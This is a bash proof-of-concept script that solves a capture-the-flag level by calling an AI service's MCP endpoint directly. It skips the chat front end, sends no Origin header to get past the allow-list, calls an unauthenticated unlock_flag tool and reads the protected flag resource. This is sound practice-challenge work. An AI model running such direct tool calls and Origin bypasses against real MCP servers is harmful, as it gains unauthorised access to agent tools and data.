#!/usr/bin/env bash
# ARKX CTF — Advanced L7 "Master of Resources" — MCP direct-access PoC
# Vulnerability: the protected flag is an MCP resource on /level/7/mcp that is
# served to any client holding a valid session; unlock_flag is self-service and
# the Origin allow-list only blocks browsers. Bypass the decoy chat entirely.
#
# Deterministic & parameterized — NO hardcoded credentials.
# Usage:
#   export MCP_COOKIE='refreshToken=...; idToken=...; accessToken=...; sessionId=...'
#   bash L7-mcp.sh
set -euo pipefail

BASE="${BASE:-https://ctf.arkx.ninja}"
MCP="$BASE/level/7/mcp"
: "${MCP_COOKIE:?Set MCP_COOKIE to your authenticated session cookie header (from DevTools)}"

CT='Content-Type: application/json'
ACCEPT='Accept: application/json, text/event-stream'   # Streamable-HTTP MCP

# 1) initialize — capture the mcp-session-id. curl sends NO Origin header: that is the bypass.
hdr="$(mktemp)"
curl -s -D "$hdr" -o /dev/null -X POST "$MCP" -b "$MCP_COOKIE" -H "$CT" -H "$ACCEPT" \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"poc","version":"1.0"}}}'
SID="$(grep -i '^mcp-session-id' "$hdr" | tr -d '\r' | awk '{print $2}')"
rm -f "$hdr"
[ -n "$SID" ] || { echo "[-] No mcp-session-id returned (check session validity / Origin gate)"; exit 1; }
echo "[*] mcp-session-id captured"

rpc() { curl -s -X POST "$MCP" -b "$MCP_COOKIE" -H "$CT" -H "$ACCEPT" -H "Mcp-Session-Id: $SID" -d "$1"; echo; }

# 2) complete the handshake (notification -> 202, empty body)
rpc '{"jsonrpc":"2.0","method":"notifications/initialized"}' >/dev/null || true

# 3) enumerate -> the sensitive resource is advertised to the caller
echo "[*] resources/list:";  rpc '{"jsonrpc":"2.0","id":2,"method":"resources/list"}'

# 4) read while locked -> "flag is locked"
echo "[*] read (locked):";   rpc '{"jsonrpc":"2.0","id":3,"method":"resources/read","params":{"uri":"resource://flag"}}'

# 5) self-service unlock (no arguments, no authorization)
echo "[*] unlock_flag:";     rpc '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"unlock_flag","arguments":{}}}'

# 6) read again -> the flag
echo "[*] read (unlocked):"
OUT="$(rpc '{"jsonrpc":"2.0","id":5,"method":"resources/read","params":{"uri":"resource://flag"}}')"
echo "$OUT"
echo "[+] FLAG: $(echo "$OUT" | grep -oE 'flag-[0-9a-z]{4,}' | head -1)"
